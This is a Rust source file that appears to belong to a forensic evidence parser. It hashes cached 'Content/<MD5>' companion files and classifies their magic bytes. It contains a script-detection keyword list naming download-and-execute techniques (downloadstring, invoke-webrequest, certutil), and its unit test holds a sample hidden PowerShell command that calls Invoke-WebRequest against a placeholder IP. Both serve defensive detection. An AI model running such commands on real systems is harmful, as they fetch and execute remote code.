use std::{
    fs::{self, File},
    io::Read,
    path::Path,
    sync::atomic::{AtomicBool, Ordering},
};

use sha2::{Digest, Sha256};

use crate::model::{ArtifactSink, InputMessage, ParseConfig, ParseStats, PluginError, Warning};

const MAX_COMPANIONS: usize = 1_024;
const SNIFF_PREFIX_BYTES: usize = 4_096;
const STREAM_CHUNK_BYTES: usize = 64 * 1024;

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ContentCompanionInfo {
    pub name: String,
    pub sha256: String,
    pub size: u64,
    pub content_type_hint: String,
}

/// Finds and validates an optional staged `Content/<MD5>` companion without modifying evidence.
pub fn inspect_content_companion(
    input: &InputMessage,
    cache_entry_name: &str,
    computed_url_md5: &str,
    config: &ParseConfig,
    cancelled: &AtomicBool,
    sink: &mut dyn ArtifactSink,
    stats: &mut ParseStats,
) -> Result<Option<ContentCompanionInfo>, PluginError> {
    if input.companions.len() > MAX_COMPANIONS {
        return Err(PluginError::Malformed(format!(
            "companion count {} exceeds hard limit {MAX_COMPANIONS}",
            input.companions.len()
        )));
    }

    let mut matched: Option<ContentCompanionInfo> = None;
    for companion in &input.companions {
        check_cancelled(cancelled)?;
        stats.companions_examined += 1;

        if companion == &input.staged_path {
            continue;
        }
        // Skip companions explicitly located inside a MetaData directory (we only correlate Content).
        if parent_dir_is(companion, "MetaData") {
            continue;
        }

        let Some(name) = companion.file_name().and_then(|v| v.to_str()) else {
            continue;
        };
        if !name.eq_ignore_ascii_case(cache_entry_name)
            && !name.eq_ignore_ascii_case(computed_url_md5)
        {
            continue;
        }

        let meta = match fs::symlink_metadata(companion) {
            Ok(meta) => meta,
            Err(err) => {
                emit_warning(
                    sink,
                    stats,
                    "UNREADABLE_CONTENT_COMPANION",
                    format!("matching Content companion {name:?} could not be inspected: {err}"),
                )?;
                continue;
            }
        };

        if meta.file_type().is_symlink() || !meta.is_file() {
            emit_warning(
                sink,
                stats,
                "UNSAFE_CONTENT_COMPANION",
                format!(
                    "matching Content companion {name:?} is a symlink or non-regular file and was rejected"
                ),
            )?;
            continue;
        }

        if meta.len() > config.max_companion_bytes {
            emit_warning(
                sink,
                stats,
                "CONTENT_COMPANION_TOO_LARGE",
                format!(
                    "matching Content companion {name:?} ({} bytes) exceeds configured limit ({} bytes) and was not hashed",
                    meta.len(),
                    config.max_companion_bytes
                ),
            )?;
            continue;
        }

        if matched.is_some() {
            emit_warning(
                sink,
                stats,
                "DUPLICATE_CONTENT_COMPANION",
                format!("multiple staged Content companions match {cache_entry_name:?}; keeping first"),
            )?;
            continue;
        }

        let info = hash_and_sniff_companion(companion, name, config.max_companion_bytes, cancelled)?;
        matched = Some(info);
    }

    Ok(matched)
}

fn hash_and_sniff_companion(
    path: &Path,
    name: &str,
    max_bytes: u64,
    cancelled: &AtomicBool,
) -> Result<ContentCompanionInfo, PluginError> {
    let mut file = File::open(path)?;
    let mut hasher = Sha256::new();
    let mut sniff_buf = Vec::with_capacity(SNIFF_PREFIX_BYTES);
    let mut total: u64 = 0;
    let mut chunk = vec![0u8; STREAM_CHUNK_BYTES];

    loop {
        check_cancelled(cancelled)?;
        let n = file.read(&mut chunk)?;
        if n == 0 {
            break;
        }
        total = total.saturating_add(n as u64);
        if total > max_bytes {
            return Err(PluginError::InputTooLarge {
                actual: total,
                limit: max_bytes,
            });
        }
        let slice = &chunk[..n];
        hasher.update(slice);
        if sniff_buf.len() < SNIFF_PREFIX_BYTES {
            let take = (SNIFF_PREFIX_BYTES - sniff_buf.len()).min(n);
            sniff_buf.extend_from_slice(&slice[..take]);
        }
    }

    let sha256 = hex::encode(hasher.finalize());
    let content_type_hint = sniff_content_magic(&sniff_buf).to_owned();
    Ok(ContentCompanionInfo {
        name: name.to_owned(),
        sha256,
        size: total,
        content_type_hint,
    })
}

/// Sniffs content magic from the leading bytes of a cached `Content/<MD5>` payload.
///
/// Distinguishes `PE`, `ZIP`, `PDF`, `CAB`, `PEM`, `X509 DER`, `script`, `text`, `binary`, and `empty`.
pub fn sniff_content_magic(prefix: &[u8]) -> &'static str {
    if prefix.is_empty() {
        return "empty";
    }

    // Windows PE executable (`MZ` header with valid `e_lfanew` -> `PE\0\0`, or `MZ` + `PE\0\0`)
    if is_pe(prefix) {
        return "PE";
    }

    // ZIP archive (including Office OOXML / JAR / APK)
    if prefix.starts_with(b"PK\x03\x04")
        || prefix.starts_with(b"PK\x05\x06")
        || prefix.starts_with(b"PK\x07\x08")
    {
        return "ZIP";
    }

    // PDF document
    if prefix.starts_with(b"%PDF-") {
        return "PDF";
    }

    // Microsoft Cabinet (common for Windows AuthRoot CTL `authrootstl.cab`)
    if prefix.starts_with(b"MSCF\x00\x00\x00\x00") {
        return "CAB";
    }

    // PEM encoded certificate / CRL / key / CMS
    let trimmed_bom = prefix.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(prefix);
    let trimmed_ws = trim_leading_ascii_whitespace(trimmed_bom);
    if trimmed_ws.starts_with(b"-----BEGIN ") {
        return "PEM";
    }

    // ASN.1 DER SEQUENCE (X.509 certificate, CRL, OCSP response, PKCS#7 / CTL)
    if is_x509_der(prefix) {
        return "X509 DER";
    }

    // Text or script detection (UTF-8 / ASCII prefix)
    if let Some(text) = decode_text_prefix(trimmed_bom) {
        if looks_like_script(&text) {
            return "script";
        }
        return "text";
    }

    "binary"
}

fn is_pe(prefix: &[u8]) -> bool {
    if !prefix.starts_with(b"MZ") {
        return false;
    }
    if prefix.len() >= 0x40 {
        let pe_offset =
            u32::from_le_bytes([prefix[0x3C], prefix[0x3D], prefix[0x3E], prefix[0x3F]]) as usize;
        if let Some(sig) = pe_offset
            .checked_add(4)
            .and_then(|end| prefix.get(pe_offset..end))
            && sig == b"PE\0\0"
        {
            return true;
        }
    }
    prefix.windows(4).any(|w| w == b"PE\0\0")
}

fn is_x509_der(prefix: &[u8]) -> bool {
    if prefix.len() < 4 || prefix[0] != 0x30 {
        return false;
    }
    let len_byte = prefix[1];
    // Long-form ASN.1 DER length (0x81..=0x84) is non-ASCII and standard for certs/CRLs/CTLs.
    if (0x81..=0x84).contains(&len_byte) {
        let len_octets = (len_byte & 0x7F) as usize;
        let inner_idx = 2 + len_octets;
        if let Some(&inner_tag) = prefix.get(inner_idx) {
            // 0x30 = SEQUENCE (TBSCertificate/TBSCertList), 0x06 = OID (PKCS#7/CTL),
            // 0x0A = ENUMERATED (OCSPResponseStatus), 0xA0 = explicit tag [0], 0x02 = INTEGER
            return matches!(inner_tag, 0x30 | 0x06 | 0x0A | 0xA0 | 0x02);
        }
    }
    // Short-form DER SEQUENCE (< 128 bytes): require inner ASN.1 tag AND non-text byte presence
    // so plain ASCII strings starting with '0' (0x30) are never misclassified as DER.
    if (0x02..=0x7F).contains(&len_byte) {
        let inner_tag = prefix[2];
        let has_binary = prefix.iter().any(|&b| b < 0x09 || (b > 0x0D && b < 0x20) || b >= 0x7F);
        if has_binary && matches!(inner_tag, 0x30 | 0x06 | 0x0A | 0xA0 | 0x02) {
            return true;
        }
    }
    false
}

fn trim_leading_ascii_whitespace(mut bytes: &[u8]) -> &[u8] {
    while let Some((&first, rest)) = bytes.split_first() {
        if first.is_ascii_whitespace() {
            bytes = rest;
        } else {
            break;
        }
    }
    bytes
}

fn decode_text_prefix(bytes: &[u8]) -> Option<String> {
    if bytes.is_empty() || bytes.contains(&0) {
        return None;
    }
    // Trim up to 3 trailing bytes in case a multi-byte UTF-8 sequence was cut at SNIFF_PREFIX_BYTES.
    let text = match std::str::from_utf8(bytes) {
        Ok(s) => s,
        Err(err) => {
            if err.error_len().is_none() && err.valid_up_to() > 0 {
                std::str::from_utf8(&bytes[..err.valid_up_to()]).ok()?
            } else {
                return None;
            }
        }
    };

    let mut total_chars = 0usize;
    let mut printable = 0usize;
    for ch in text.chars() {
        total_chars += 1;
        if !ch.is_control() || matches!(ch, '\n' | '\r' | '\t') {
            printable += 1;
        }
    }
    if total_chars == 0 || printable * 10 < total_chars * 9 {
        return None;
    }
    Some(text.to_owned())
}

fn looks_like_script(text: &str) -> bool {
    let trimmed = text.trim_start();
    let lower = trimmed.to_ascii_lowercase();
    const PREFIX_MARKERS: &[&str] = &[
        "#!",
        "@echo off",
        "@echo ",
        "<script",
        "<hta:application",
        "<?xml",
        "powershell",
        "pwsh",
        "function ",
        "param(",
        "import-module ",
        "dim ",
        "sub ",
        "option explicit",
    ];
    if PREFIX_MARKERS.iter().any(|m| lower.starts_with(m)) {
        return true;
    }
    const BODY_MARKERS: &[&str] = &[
        "invoke-expression",
        "invoke-webrequest",
        "new-object ",
        "downloadstring(",
        "downloadfile(",
        "wscript.shell",
        "createobject(",
        "cmd.exe /c",
        "certutil ",
        "<script>",
        "eval(",
    ];
    BODY_MARKERS.iter().any(|m| lower.contains(m))
}

fn parent_dir_is(path: &Path, expected: &str) -> bool {
    path.parent()
        .and_then(Path::file_name)
        .and_then(|n| n.to_str())
        .is_some_and(|name| name.eq_ignore_ascii_case(expected))
}

fn emit_warning(
    sink: &mut dyn ArtifactSink,
    stats: &mut ParseStats,
    code: &str,
    message: String,
) -> Result<(), PluginError> {
    sink.warning(Warning {
        code: code.into(),
        message,
    })?;
    stats.warnings += 1;
    Ok(())
}

fn check_cancelled(cancelled: &AtomicBool) -> Result<(), PluginError> {
    if cancelled.load(Ordering::Relaxed) {
        Err(PluginError::Cancelled)
    } else {
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::sniff_content_magic;

    #[test]
    fn sniffs_all_expected_content_types() {
        // PE
        let mut pe = vec![0u8; 0x80];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3C..0x40].copy_from_slice(&0x40u32.to_le_bytes());
        pe[0x40..0x44].copy_from_slice(b"PE\0\0");
        assert_eq!(sniff_content_magic(&pe), "PE");

        // ZIP
        assert_eq!(sniff_content_magic(b"PK\x03\x04\x14\x00\x00\x00"), "ZIP");

        // PDF
        assert_eq!(sniff_content_magic(b"%PDF-1.7\n%"), "PDF");

        // CAB
        assert_eq!(sniff_content_magic(b"MSCF\x00\x00\x00\x00\x01\x02"), "CAB");

        // PEM
        assert_eq!(
            sniff_content_magic(b"-----BEGIN CERTIFICATE-----\nMIIB...\n"),
            "PEM"
        );

        // X509 DER (long-form SEQUENCE containing TBSCertList SEQUENCE)
        assert_eq!(
            sniff_content_magic(&[0x30, 0x82, 0x02, 0x10, 0x30, 0x82, 0x01, 0x50]),
            "X509 DER"
        );

        // Plain ASCII starting with '0' must NOT be misclassified as X509 DER
        assert_eq!(sniff_content_magic(b"0123456789 hello world\n"), "text");

        // Script
        assert_eq!(
            sniff_content_magic(b"powershell -nop -w hidden -c Invoke-WebRequest http://1.2.3.4"),
            "script"
        );
        assert_eq!(sniff_content_magic(b"@echo off\r\ncalc.exe\r\n"), "script");

        // Empty & binary
        assert_eq!(sniff_content_magic(b""), "empty");
        assert_eq!(sniff_content_magic(&[0xFF, 0x00, 0xFE, 0x01]), "binary");
    }
}
